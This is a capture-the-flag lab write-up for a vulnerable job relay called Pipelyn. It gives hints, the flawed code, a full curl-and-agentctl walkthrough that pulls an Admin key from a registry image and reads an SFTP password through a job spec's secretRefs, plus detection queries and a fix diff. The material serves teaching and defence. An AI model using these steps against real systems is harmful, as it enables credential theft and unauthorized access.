# 9 Tailored Spec

<!-- flag: FLAG_09 -->

!!! info "Builds on an earlier challenge"
    This page uses [One Registry](08-one-registry.md): you need its Admin key.

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (30 points in CTFd)"
    An agent fetches a job's secrets from the relay with `GET /relay/v1/jobs/<id>/secrets` (`services/api/app/routes/agents.py`). Read which secrets that route hands out, and who decides that.

??? tip "Hint 2 (75 points in CTFd)"
    The relay hands out every connection the job's spec names in `secretRefs`, and whoever submits the job writes the spec. With the Admin key from One Registry you can make a pool in HR, enroll an agent in it and submit jobs to it.

??? tip "Hint 3 (150 points in CTFd)"
    With the Admin key make a pool (`POST /api/v1/compute/pools`) and an enrollment token for it, run `agentctl enroll` with that token, submit a job to your pool whose `secretRefs` names `hr-sftp`, then `agentctl lease` and `agentctl secrets` it.

<dl class="finding">
<dt>Finding</dt><dd>F2</dd>
<dt>Severity</dt><dd><span class="sev sev-high">High</span>Write-only secrets can be read by anyone who can submit a job</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/639.html">CWE-639</a> Authorization Bypass Through User-Controlled Key<br><a href="https://cwe.mitre.org/data/definitions/522.html">CWE-522</a> Insufficiently Protected Credentials</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/">API3:2023</a> Broken Object Property Level Authorization</dd>
<dt>Challenge</dt><dd>9, Authorization, 300 points</dd>
</dl>

## Summary

Pipelyn never shows a connection's secret, not even to an Admin. But when an agent runs a job, the
relay gives it the secrets the **job spec** names, and the spec is written by whoever submits the
job. An Admin can create a pool, enroll their own agent in it, submit a job that names `hr-sftp`,
and read the password from the relay.

## Where to look

The relay's secrets route trusts `secretRefs` and `sink.secretRef` from the stored spec. The comment
gives the reasoning: Admins may use every connection their workspace can see.

<!-- source: services/api/app/routes/agents.py:99-120 hl=103,104,105,106,107,108 -->
```python title="services/api/app/routes/agents.py" linenums="99" hl_lines="5 6 7 8 9 10"
@router.get("/jobs/{job_id}/secrets")
def job_secrets(job_id: str, agent: Agent = Depends(current_agent), conn: sqlite3.Connection = Depends(get_db)) -> dict:
    job = _agent_job(conn, agent, job_id)
    spec = json.loads(job["spec_json"])
    refs = [r for r in spec.get("secretRefs", []) if isinstance(r, str)]
    sink = spec.get("sink")
    if isinstance(sink, dict) and isinstance(sink.get("secretRef"), str):
        refs.append(sink["secretRef"])
    # Only Admins can submit jobs, and an Admin may use every connection its
    # workspace can see; the job gets the ones it names.
    rows = conn.execute(
        """SELECT name, secret FROM connections
           WHERE tenant_id = :tenant AND secret IS NOT NULL
             AND (workspace_id = :ws OR EXISTS (SELECT 1 FROM json_each(shared_with_json) WHERE value = :ws))""",
        {"tenant": job["tenant_id"], "ws": job["workspace_id"]},
    ).fetchall()
    visible = {r["name"]: r["secret"] for r in rows}
    return {
        "job": job_id,
        "secrets": {name: visible[name] for name in refs if name in visible},
        "missing": [name for name in refs if name not in visible],
    }
```

Submitting a job stores the spec as it was sent; nothing checks which secrets it asks for, or who
runs the agent that will receive them.

## Normal behaviour

### Take the Admin key

Take the Admin key from the old `cell/api:1.8` image, as in [One Registry](08-one-registry.md):

```bash
PIPELYN=http://pipelyn.localhost:8080
REGISTRY=http://pipelyn.localhost:5000
AUTH="agent-pull:$(sed -n 's/^ *password: *//p' player/generated/agent-bundle.md)"
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
LAYER=$(curl -s -u "$AUTH" -H "$OCI" "$REGISTRY/v2/cell/api/manifests/1.8" | jq -r '.layers[3].digest')
ADMIN=$(curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$LAYER" | tar -xzOf - app/seed/hoppa.env \
  | sed -n 's/^ADMIN_API_KEY=//p')
echo "Admin key: ${ADMIN:0:6}..."
```

```text
Admin key: pk_8d1...
```

### See what an Admin may read

The Admin key reads HR's connections. Secrets show up only as `has_secret`:

```bash
curl -s "$PIPELYN/api/v1/workspaces/hr/connections" -H "Authorization: Bearer $ADMIN" \
  | jq -c '.[] | {name, type, has_secret}'
```

```text
{"name":"crm-prod","type":"rest","has_secret":true}
{"name":"hr-sftp","type":"sftp","has_secret":true}
```

### Ask the relay without an agent

The relay only talks to enrolled agents that sign their requests:

```bash
curl -s http://pipelyn.localhost:8443/relay/v1/jobs; echo
```

```text
{"detail":"signed agent request required (X-Agent-Id, X-Agent-Timestamp, X-Agent-Signature)"}
```

## Exploit

### Make a pool and an enrollment token

An Admin may make compute pools. Create one in HR and a one-time enrollment token for it. The random suffix lets you run this
again:

```bash
POOL=mila-laptop-$RANDOM
curl -s "$PIPELYN/api/v1/compute/pools" -H "Authorization: Bearer $ADMIN" -H 'Content-Type: application/json' \
  -d "{\"workspace\": \"hr\", \"name\": \"$POOL\"}" | jq -c '{name, workspace, enrollment}'
TOKEN=$(curl -s -X POST "$PIPELYN/api/v1/compute/pools/$POOL/enrollment-tokens" \
  -H "Authorization: Bearer $ADMIN" | jq -r .token)
```

```text
{"name":"mila-laptop-7472","workspace":"hr","enrollment":"open"}
```

### Enroll your own agent

Enroll your own agent with `agentctl`. It generates the agent's key and keeps it in the `agentctl`
volume:

```bash
docker compose run --rm agentctl enroll --token "$TOKEN" --name mila-laptop
```

```text
HTTP 201 POST /relay/v1/agents/enroll
{
  "agent_id": "agt_f59fa152c594",
  "name": "mila-laptop",
  "pool": "mila-laptop-7472"
}
```

(`agentctl` enrolls once. To start over, remove its volume: `docker volume rm pipelyn_agentctl`.)

### Submit a job that names the secret

Submit a job to your pool whose spec names the secret you want in `secretRefs`:

```bash
JOB=$(curl -s "$PIPELYN/api/v1/compute/jobs" -H "Authorization: Bearer $ADMIN" -H 'Content-Type: application/json' \
  -d "{\"pool\": \"$POOL\", \"spec\": {\"pipeline\": \"timesheets-weekly\",
       \"inputPath\": \"/srv/hr/inbox/timesheets.csv\", \"secretRefs\": [\"hr-sftp\"]}}" | jq -r .id)
echo "$JOB"
```

```text
job_75617a100791
```

### Lease the job and ask for its secrets

Lease it with your agent, then ask the relay for the job's secrets:

```bash
docker compose run --rm agentctl lease "$JOB" | jq -c '{id, spec}'
docker compose run --rm agentctl secrets "$JOB"
```

```text
HTTP 200 POST /relay/v1/jobs/job_75617a100791/lease
{"id":"job_75617a100791","spec":{"pipeline":"timesheets-weekly","inputPath":"/srv/hr/inbox/timesheets.csv","secretRefs":["hr-sftp"]}}
HTTP 200 GET /relay/v1/jobs/job_75617a100791/secrets
{
  "job": "job_75617a100791",
  "secrets": {
    "hr-sftp": "PIPE{tailored_spec_…}"
  },
  "missing": []
}
```

The password of `hr-sftp` is the flag. HR's audit log shows `job.submitted` for your job, but not
which secrets it asked for.

## Why it works

"An Admin may use every connection" was turned into "a job may receive every secret it names", and
the job's author decides the names. Using a connection (letting the engine log in with it) and
reading its secret are different permissions; the relay only had the first in mind. The agent at
the other end is no guarantee either: any Admin can enroll one, and then the secret is on a machine
they control.

## Detect it

The setup leaves clear traces in HR's audit log, newest first: a new pool, an enrollment token, a new
agent and a job, all within seconds and all by the Admin key's account:

```bash
curl -s "$PIPELYN/api/v1/workspaces/hr/audit?limit=50" -H "Authorization: Bearer $ADMIN" \
  | jq -c '[.[] | select(.action | test("^(pool|agent|job)[.]"))][:4][] | {at, actor, action, target}'
```

```text
{"at":"2026-12-21T12:46:09Z","actor":"ops-bootstrap@hoppa.ctf","action":"job.submitted","target":"job_e8c4a9cb4399"}
{"at":"2026-12-21T12:46:09Z","actor":"agent:mila-laptop","action":"agent.enrolled","target":"agt_c69b5916b6fd"}
{"at":"2026-12-21T12:46:09Z","actor":"ops-bootstrap@hoppa.ctf","action":"pool.enrollment_token.created","target":"pool_96e285f6bd2c"}
{"at":"2026-12-21T12:46:09Z","actor":"ops-bootstrap@hoppa.ctf","action":"pool.created","target":"pool_96e285f6bd2c"}
```

<!-- detect: "actor":"agent:mila-laptop","action":"agent.enrolled" -->

What the log does not show is the secret leaving: the relay hands out secrets without an audit
entry. The rules: log every secret hand-out with job, agent and connection, and alert when an agent
receives a secret for the first time.

## Fix

Decide the secrets on the server, from what the pipeline is allowed to use, never from the spec:

```diff
--- a/services/api/app/routes/agents.py
+++ b/services/api/app/routes/agents.py
@@ def job_secrets(job_id: str, agent: Agent = Depends(current_agent), conn: sqlite3.Connection = Depends(get_db)) -> dict:
     job = _agent_job(conn, agent, job_id)
-    spec = json.loads(job["spec_json"])
-    refs = [r for r in spec.get("secretRefs", []) if isinstance(r, str)]
-    sink = spec.get("sink")
-    if isinstance(sink, dict) and isinstance(sink.get("secretRef"), str):
-        refs.append(sink["secretRef"])
+    # A job gets the connections its pipeline is bound to, as approved in the
+    # workspace; what the spec asks for does not matter.
+    refs = pipeline_connections(conn, job["workspace_id"], json.loads(job["spec_json"]).get("pipeline"))
```

Also audit every secret handed out (job, agent, connection name), and keep the agents that may
receive secrets on a list that a second person approves.

## In real life

- Pentest finding **F2**.
- [CWE-639](https://cwe.mitre.org/data/definitions/639.html) Authorization Bypass Through User-Controlled Key: the spec names the secrets.
- [CWE-522](https://cwe.mitre.org/data/definitions/522.html) Insufficiently Protected Credentials: write-only secrets can be read back.
- OWASP API Security Top 10 2023: [API3:2023 Broken Object Property Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/), the client controls a property, `secretRefs`, that decides what it gets.
